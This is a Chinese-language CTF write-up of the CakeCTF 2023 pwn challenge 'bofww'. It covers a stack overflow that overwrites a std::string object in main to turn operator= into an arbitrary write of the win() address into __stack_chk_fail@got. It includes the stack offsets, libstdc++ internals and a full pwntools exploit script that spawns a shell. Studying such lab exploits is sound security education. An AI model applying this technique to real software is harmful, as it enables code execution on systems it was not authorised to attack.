# Bofww Writeup

## 题目信息
- 比赛：CakeCTF 2023
- 类别：pwn
- 题名：bofww (buffer overflow with win function)
- 作者：ptr-yudai
- 连接方式：`nc target 1337`

## 题目文件
- `main.cpp` —— 源码（附件）
- `bofww` —— 目标 ELF（amd64）

## 源码

```cpp
#include <iostream>

void win() {
  std::system("/bin/sh");
}

void input_person(int& age, std::string& name) {
  int _age;
  char _name[0x100];
  std::cout << "What is your first name? ";
  std::cin >> _name;            // <--- 无长度限制的输入，存在溢出
  std::cout << "How old are you? ";
  std::cin >> _age;
  name = _name;                  // <--- std::string::operator=(const char*)
  age = _age;
}

int main() {
  int age;
  std::string name;
  input_person(age, name);
  std::cout << "Information:" << std::endl
            << "Age: " << age << std::endl
            << "Name: " << name << std::endl;
  return 0;
}

__attribute__((constructor))
void setup(void) {
  std::setbuf(stdin, NULL);
  std::setbuf(stdout, NULL);
}
```

## 二进制保护

```
Arch:     amd64-64-little
RELRO:    Partial RELRO   <-- GOT 可写
Stack:    Canary found     <-- 栈金丝雀
NX:       NX enabled       <-- 栈不可执行
PIE:      No PIE (0x400000)<-- 基址固定
```

关键符号（No PIE，地址固定）：
- `win` (符号名 `_Z3winv`) = `0x4012f6`，内部 `call system("/bin/sh")`
- `__stack_chk_fail` 的 GOT = `0x404050`（懒绑定，初始值为 PLT 解析桩 `0x40119a`）

## 漏洞分析

`std::cin >> _name` 中 `_name` 是 `char[0x100]`，而 `operator>>(istream&, char*)`
是**无界**版本（按空白分隔，不限制长度），可向 `_name` 写入任意长度数据 →
经典栈溢出。

但是程序开启了 **Stack Canary**，且 `input_person` 末尾有金丝雀校验。
要直接覆盖 `input_person` 的返回地址就必须先知道金丝雀，而本题
**没有任何泄漏金丝雀的途径**（`name = _name` 用 `strlen` 拷贝，金丝雀低位是
`\x00` 会截断；且一旦金丝雀被破坏，`__stack_chk_fail` 会在 `main` 打印之前
直接 abort，无法泄漏）。所以"直接覆盖返回地址跳到 win"这条路走不通。

### 关键思路：利用 `std::string` 结构实现任意地址写

注意 `name` 是 `main` 中的局部 `std::string`，按**引用**传入 `input_person`。
`input_person` 的栈帧位于 `main` 栈帧**下方**（低地址），`_name` 溢出时向高地址
增长，会**越过 `input_person` 自身的金丝雀 / saved rbp / 返回地址，继续写进
`main` 的栈帧**，从而覆盖 `main` 里的 `std::string name` 结构体本身。

而 `name = _name` 这一句调用 `std::string::operator=(const char*)`，它会用
`_name` 的内容去填充 `name.ptr` 所指的内存。如果我们在溢出时把
`name.ptr` 改成 `__stack_chk_fail` 的 GOT 地址，`operator=` 就会把我们的数据
**写到 `__stack_chk_fail@got`** 上 —— 实现任意地址写。

然后把 `__stack_chk_fail@got` 改写成 `win` 的地址。这样当 `input_person` 末尾
金丝雀校验失败时，它调用 `__stack_chk_fail`，实际跳转到的就是 `win()`，
`system("/bin/sh")` 直接拿 shell。**金丝雀被破坏反而成了触发 win 的扳机。**

> 这里用 `__stack_chk_fail` 而不是 `system`/`puts` 等 GOT，是因为金丝雀校验
> 失败时**必然**会调用它，时机可控；而其他 GOT 项要么已在调用前被解析，
> 要么不一定被调用。

## `std::string` (cxx11) 结构

GCC libstdc++ 的 `__cxx11::basic_string` 在栈上占 0x20 字节：

| 偏移 | 字段 | 含义 |
|------|------|------|
| 0x00 | `_M_p` (ptr) | 指向字符串内容（内联则指向 `this+0x10`） |
| 0x08 | `_M_string_length` | 字符串长度 |
| 0x10 | `_M_capacity` / `_M_local_buf` | 容量（非内联时）或 16 字节内联缓冲 |

- 当字符串较短（≤15 字节）时 `ptr == this+0x10`，使用内联缓冲，容量视为 0xf。
- 当 `ptr != this+0x10` 时，`capacity` 取自偏移 0x10 处的值。

`operator=(const char*)` 反编译（ghidra）大致为：

```c
void operator=(basic_string *this, char *new_str) {
  size_t new_len = strlen(new_str);
  _M_replace(this, 0, *(ulong*)(this + 8), new_str, new_len);
}
```

`_M_replace(this, index=0, cur_size=length, new_str=_name, new_len)` 关键逻辑：

```c
cur_size = *(long*)(this + 8);        // 旧长度
ptr      = *(basic_string**)this;     // 数据指针
_new_len = new_len;                  // 因为 index=0、替换全部
if (ptr == this + 0x10) capacity = 0xf;     // 内联
else                  capacity = *(ulong*)(this + 0x10);  // 用我们伪造的 capacity

if (capacity < _new_len) {
    _M_mutate(...);   // 会触发堆操作 → 我们伪造的 ptr 非法 → SIGSEGV，要避开
} else {
    __dest = ptr + index;            // = 我们伪造的 ptr (= __stack_chk_fail@got)
    // ...
    memcpy(__dest, new_str, new_len); // <=== 任意写：把 _name 前 new_len 字节写到 ptr
}
*(ulong*)(this + 8) = _new_len;       // 回写长度
*(*(long*)this + _new_len) = 0;       // 在 ptr+new_len 处写 \0
```

所以要走到 `memcpy` 分支，必须让**伪造的 capacity ≥ new_len（= strlen(_name)）**，
否则会进入 `_M_mutate` 触发 `_M_dispose`/`_int_free`，对伪造的非法指针解引用 →
段错误。这就是为什么 payload 里要把偏移 0x10（capacity）也改成一个足够大的值。

## 栈布局与偏移

`input_person` 栈帧（`rbp_ip` 为其 rbp）：

| 相对 `_name[0]` 偏移 | 内容 | 备注 |
|----------------------|------|------|
| 0x000 ~ 0x0ff | `_name[0x100]` | 缓冲区 |
| 0x100 ~ 0x107 | padding | |
| 0x108 ~ 0x10f | **canary** | 被覆盖 → 触发 `__stack_chk_fail` |
| 0x110 ~ 0x117 | saved rbp (`= main rbp`) | |
| 0x118 ~ 0x11f | `input_person` 返回地址 | |
| 0x120 ~ 0x12f | `main` 局部区下部 | |
| 0x130 ~ 0x14f | **`main` 的 `std::string name` 结构** | ptr(0x130) len(0x138) cap(0x140) |

推导：`_name` 在 `rbp_ip - 0x110`；`name` 结构在 `rbp_main - 0x40`；
而 `rbp_main = rbp_ip + 0x60`，故 `name = rbp_ip + 0x20`，
相对 `_name[0]` 偏移 = `0x20 - (-0x110) = 0x130`。与实测一致。

## 构造 payload

目标：
1. `name.ptr` (offset 0x130) = `__stack_chk_fail@got = 0x404050`
2. `name.length` (offset 0x138) = `0`（让 `cur_size=0`，`_new_len = new_len`）
3. `name.capacity` (offset 0x140) = `3`（≥ `strlen(_name)` 即可走到 memcpy）
4. `_name` 内容（前几字节）= `win` 地址的低字节，用于被 memcpy 拷到 GOT

`win = 0x4012f6` → `p64(win) = f6 12 40 00 00 00 00 00`，`strlen = 3`
（第 4 字节是 `\x00` 截断）。所以 `capacity = 3` 刚好满足 `>= 3`。

`memcpy(__stack_chk_fail@got, _name, 3)` 会把 `f6 12 40` 写到 GOT 的低 3 字节，
随后 `operator=` 还会在 `ptr+3` 处写一个 `\x00`（第 4 字节也置 0）。
GOT 原值 `0x40119a`（字节 `9a 11 40 00 ...`）→ 改写后 `f6 12 40 00 00 ...`
= `0x4012f6` = `win`。

随后 `input_person` 末尾金丝雀校验失败 → `call __stack_chk_fail@plt`
→ `jmp [got]` → `jmp 0x4012f6` → `win()` → `system("/bin/sh")`。

## 利用脚本

```python
#!/usr/bin/env python3
from pwn import *

elf = context.binary = ELF("./bofww", checksec=False)

def start():
    if args.REMOTE:
        return remote(args.HOST or "target", int(args.PORT or 1337))
    return process([elf.path])

io = start()

win                 = 0x4012f6                     # _Z3winv
stack_chk_fail_got  = elf.got["__stack_chk_fail"]  # 0x404050

payload  = p64(win)                       # _name[0:8] = win 的字节（memcpy 拷前 3 字节）
payload  = payload.ljust(0x130, b"\x00")  # 填到 main 的 std::string name 结构处
payload += flat(
    stack_chk_fail_got,   # name.ptr    -> __stack_chk_fail@got
    0,                    # name.length -> 0
    0x3,                  # name.capacity >= strlen(_name)=3，避免 _M_mutate
)

io.sendline(payload)
io.sendline(b"1337")        # 任意 _age 即可

io.interactive()
```

运行后得到 shell：

```
$ ls
Dockerfile  bofww  flag-*.txt  main.cpp  ...
$ cat /flag-*.txt
***REDACTED***
```

> 注意：flag 文件被 Dockerfile 重命名为 `/flag-<md5>.txt`，用 `cat /flag*.txt`
> 通配即可读到（原赛题 flag 为 `***REDACTED***`）。

## 解题流程小结

1. `checksec`：Partial RELRO（GOT 可写）+ Canary + NX + No PIE，且二进制带
   `win()` 符号 → 考虑改写 GOT。
2. 溢出点在 `input_person` 的 `cin >> _name`，可越过自身金丝雀写进 `main`
   的 `std::string name` 结构。
3. 不需要泄漏金丝雀：直接破坏它，并把 `__stack_chk_fail@got` 重定向到 `win`，
   让"金丝雀失败"本身成为调用 `win` 的触发条件。
4. 关键细节：伪造 `name` 的 `ptr/length/capacity`，让 `operator=` 走
   `memcpy` 分支（capacity ≥ strlen），从而把 `win` 字节写入 GOT，
   避开 `_M_mutate` 的非法解引用。
5. 拿到 shell 后 `cat /flag*.txt` 获取 flag。

## Flag

`***REDACTED***`